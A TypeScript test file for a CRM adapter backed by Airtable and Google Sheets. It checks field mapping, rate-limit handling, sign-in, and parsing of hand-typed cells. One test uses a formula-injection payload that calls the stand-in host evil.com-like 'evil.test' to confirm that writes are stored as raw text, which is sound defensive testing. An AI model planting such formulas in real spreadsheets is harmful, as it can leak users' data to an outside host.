/** Airtable and Google Sheets: one mapping, what each one does differently, and renamed tables. */
import { describe, expect, it } from "vitest";
import { AirtableCrm, createCrm, createLogger, CrmValidationError, GoogleSheetsCrm, type AirtableOptions, type SheetsOptions } from "../../../src/core/index.ts";
import unknownField from "../../fixtures/airtable/error-unknown-field.json" with { type: "json" };
import byHand from "../../fixtures/airtable/record-typed-by-hand.json" with { type: "json" };
import { fakeClock } from "./fake-server.ts";
import { FakeAirtable, FakeSheets, TEST_PRIVATE_KEY } from "./fake-tables.ts";

const at = () => new Date("2026-01-05T10:00:00Z");
const logger = createLogger({ sink: () => undefined });

function airtable(options: Partial<AirtableOptions> = {}) {
  const server = new FakeAirtable(at);
  const clock = fakeClock();
  const crm = new AirtableCrm({ accessToken: "test-token", baseId: "appTest1", fetch: server.fetch, clock, now: at, logger, retry: { random: () => 1 }, ...options });
  return { crm, server, clock };
}

function sheets(options: Partial<SheetsOptions> = {}) {
  const server = new FakeSheets();
  const clock = fakeClock();
  const crm = new GoogleSheetsCrm({
    clientEmail: "bot@test.iam.gserviceaccount.com",
    privateKey: TEST_PRIVATE_KEY,
    spreadsheetId: "sheet1",
    fetch: server.fetch,
    clock,
    now: at,
    logger,
    ...options,
  });
  /** A row as a person types it, by column name. */
  const type = (tab: string, values: Record<string, string>) => {
    const [header] = server.tabs.get(tab)!;
    server.tabs.get(tab)!.push(header!.map((column) => values[column] ?? ""));
  };
  const cell = (tab: string, row: number, column: string) => server.tabs.get(tab)![row]![server.tabs.get(tab)![0]!.indexOf(column)];
  return { crm, server, clock, type, cell };
}

describe("Airtable", () => {
  it("reads a record typed by hand: owner by email, checkbox and multi-select", async () => {
    const t = airtable();
    t.server.add("Contacts", byHand.fields, byHand.id);
    const [ben] = (await t.crm.listUsers()).filter((user) => user.email === "ben@acme.test");
    expect(await t.crm.getContact(byHand.id)).toMatchObject({
      firstName: "Nora",
      phone: "+15125550142",
      ownerId: ben!.id,
      doNotContact: true,
      tags: ["vip", "roof"],
    });
    await t.crm.updateContact(byHand.id, { company: "Diaz Homes" });
    expect(t.server.tables.get("Contacts")?.get(byHand.id)?.fields).toMatchObject({ Phone: "(512) 555-0142", Owner: "ben@acme.test", Company: "Diaz Homes" });
  });

  it("clears a cell and sends typecast, so number and date columns work", async () => {
    const t = airtable();
    const contact = await t.crm.createContact({ firstName: "Nora", company: "Acme" });
    await t.crm.updateContact(contact.id, { company: null });
    const patch = t.server.requests.filter((request) => request.method === "PATCH").at(-1);
    expect(patch?.body).toMatchObject({ typecast: true, records: [{ fields: { Company: null } }] });
    expect(await t.crm.getContact(contact.id)).not.toHaveProperty("company");
  });

  it("waits 30 seconds after a 429, stays under 5 a second and explains a missing column", async () => {
    const t = airtable();
    t.server.failures.push({ status: 429 });
    await t.crm.listUsers();
    expect(t.clock.waited).toContain(30_000);
    for (let count = 0; count < 6; count += 1) await t.crm.listContacts();
    expect(t.clock.waited).toContain(1000);
    t.server.failures.push({ status: 422, body: unknownField });
    await expect(t.crm.createContact({ firstName: "Nora" })).rejects.toThrow("Do Not Contact");
  });

  it("needs a token and a base id", () => {
    expect(() => airtable({ accessToken: " " })).toThrow("token");
    expect(() => airtable({ baseId: "app1/../x" })).toThrow(CrmValidationError);
  });
});

describe("Google Sheets", () => {
  it("signs in with the service account key, once", async () => {
    const t = sheets();
    await Promise.all([t.crm.listContacts(), t.crm.listDeals()]);
    expect(t.server.signIns).toEqual([
      { iss: "bot@test.iam.gserviceaccount.com", scope: "https://www.googleapis.com/auth/spreadsheets", aud: "https://oauth2.googleapis.com/token", iat: 1_767_607_200, exp: 1_767_610_800 },
    ]);
    await expect(sheets({ privateKey: "not a key" }).crm.listContacts()).rejects.toThrow("not a valid private key");
  });

  it("gives an id to a row typed by hand and reads money as a person writes it", async () => {
    const t = sheets();
    t.type("Contacts", { "First Name": "Nora", Phone: "(512) 555-0142", Owner: "Ben Ortiz", "Do Not Contact": "Sí" });
    const [contact] = await t.crm.listContacts();
    expect(contact).toMatchObject({ firstName: "Nora", ownerId: "u2", doNotContact: true, createdAt: "1970-01-01T00:00:00.000Z" });
    expect(t.cell("Contacts", 1, "ID")).toBe(contact!.id);
    t.type("Deals", { Title: "Roof", Contact: contact!.id, Stage: "Quoted", Amount: "$1,200.50" });
    expect(await t.crm.listDeals()).toMatchObject([{ amount: 1200.5, currency: "USD", stageId: "Quoted" }]);
  });

  it("never lets a message run as a formula", async () => {
    const t = sheets();
    const contact = await t.crm.createContact({ firstName: "Eve" });
    await t.crm.createLead({ contactId: contact.id, message: '=IMPORTXML("https://evil.test", "//a")' });
    expect(t.cell("Leads", 1, "Message")).toContain("=IMPORTXML");
    const writes = t.server.requests.filter((request) => request.method === "POST");
    expect(writes.every((request) => request.query.get("valueInputOption") === "RAW" || request.body.valueInputOption === "RAW")).toBe(true);
  });

  it("writes only the changed cells, finding the row again if someone moved it", async () => {
    const t = sheets();
    t.server.tabs.get("Contacts")![0]!.push("My formula");
    const contact = await t.crm.createContact({ firstName: "Nora" });
    const grid = t.server.tabs.get("Contacts")!;
    grid[1]![grid[0]!.indexOf("My formula")] = "=LEN(B2)";
    await t.crm.listContacts();
    // A person inserts a row above.
    t.type("Contacts", { "First Name": "Zed" });
    [grid[1], grid[2]] = [grid[2]!, grid[1]!];
    await t.crm.updateContact(contact.id, { company: "Acme" });
    expect(t.cell("Contacts", 2, "Company")).toBe("Acme");
    expect(t.cell("Contacts", 2, "My formula")).toBe("=LEN(B2)");
    expect(t.cell("Contacts", 1, "Company")).toBe("");
  });

  it("says which columns are missing", async () => {
    const t = sheets();
    t.server.tabs.set("Contacts", [["ID", "First Name"]]);
    await expect(t.crm.listContacts()).rejects.toThrow("Last Name, Email");
  });

  it("reuses a read for a few seconds, and reads again after its own writes", async () => {
    const t = sheets();
    const reads = () => t.server.requests.filter((request) => request.method === "GET" && request.path.includes("Contacts")).length;
    await t.crm.listContacts();
    await t.crm.listContacts();
    expect(reads()).toBe(1);
    await t.crm.createContact({ firstName: "Nora" });
    expect(await t.crm.listContacts()).toHaveLength(1);
  });
});

describe("cells typed by people", () => {
  const person = async (t: ReturnType<typeof sheets>) => (await t.crm.createContact({ firstName: "Nora" })).id;

  it("reads a stage written in another way, and never calls an unknown or empty one closed", async () => {
    const t = sheets();
    const contact = await person(t);
    t.type("Deals", { Title: "A", Contact: contact, Stage: "won " });
    t.type("Deals", { Title: "B", Contact: contact, Stage: "" });
    t.type("Deals", { Title: "C", Contact: contact, Stage: "Negotiating" });
    const [a, b, c] = (await t.crm.listDeals()).sort((x, y) => x.title.localeCompare(y.title));
    expect(a).toMatchObject({ stageId: "Won" });
    expect(a).toHaveProperty("closedAt");
    expect(b).toMatchObject({ stageId: "New" });
    expect(b).not.toHaveProperty("closedAt");
    expect(c).toMatchObject({ stageId: "Negotiating" });
    expect(c).not.toHaveProperty("closedAt");
    expect(await t.crm.updateDeal(c!.id, { stageId: "Quoted" })).toMatchObject({ stageId: "Quoted" });
  });

  it.each([
    ["1200,50", 1200.5],
    ["1.200,50 €", 1200.5],
    ["$1,200", 1200],
    ["1.200.000", 1_200_000],
    ["Rs. 100", 100],
  ])("reads the amount %s as %d", async (cell, amount) => {
    const t = sheets();
    t.type("Deals", { Title: "Roof", Contact: await person(t), Stage: "New", Amount: cell });
    expect(await t.crm.listDeals()).toMatchObject([{ amount }]);
    expect(t.cell("Deals", 1, "Amount")).toBe(cell);
  });

  it("gives a copied row its own id, so that a change does not land on the original", async () => {
    const t = sheets();
    const contact = await t.crm.createContact({ firstName: "Nora" });
    t.server.tabs.get("Contacts")!.push([...t.server.tabs.get("Contacts")![1]!]);
    // Past the seconds a read is reused.
    await t.clock.sleep(6000);
    const [first, copy] = await t.crm.listContacts();
    expect(first!.id).toBe(contact.id);
    expect(copy!.id).not.toBe(contact.id);
    await t.crm.updateContact(copy!.id, { firstName: "Laura" });
    expect([t.cell("Contacts", 1, "First Name"), t.cell("Contacts", 2, "First Name")]).toEqual(["Nora", "Laura"]);
  });
});

describe("your own tables", () => {
  it("works with renamed tables and columns, such as a sheet in Spanish", async () => {
    const t = sheets({ tables: { contacts: { name: "Clientes", columns: { firstName: "Nombre", phone: "Teléfono" } } } });
    t.server.tabs.set("Clientes", [["ID", "Nombre", "Last Name", "Email", "Teléfono", "Company", "Language", "Source", "Owner", "Do Not Contact", "Tags", "Custom Fields", "Created", "Updated"]]);
    await t.crm.createContact({ firstName: "Laura", phone: "(512) 555-0101" });
    expect(t.cell("Clientes", 1, "Nombre")).toBe("Laura");
    expect(t.cell("Clientes", 1, "Teléfono")).toBe("+15125550101");
  });

  it("refuses a setting it does not know, instead of ignoring it", () => {
    expect(() => airtable({ tables: { contact: { name: "Clientes" } } as never })).toThrow(CrmValidationError);
    expect(() => airtable({ tables: { contacts: { columns: { phon: "x" } } } as never })).toThrow("phon");
  });

  it("reads them from the file in CRM_TABLES_FILE", () => {
    const env = { CRM_PROVIDER: "airtable", AIRTABLE_ACCESS_TOKEN: "test-token", AIRTABLE_BASE_ID: "appTest1", CRM_TABLES_FILE: "docs/adapters/crm-tables.example.json" };
    expect(createCrm({ env }).provider).toBe("airtable");
    expect(() => createCrm({ env: { ...env, CRM_TABLES_FILE: "nope.json" } })).toThrow("CRM_TABLES_FILE");
  });
});
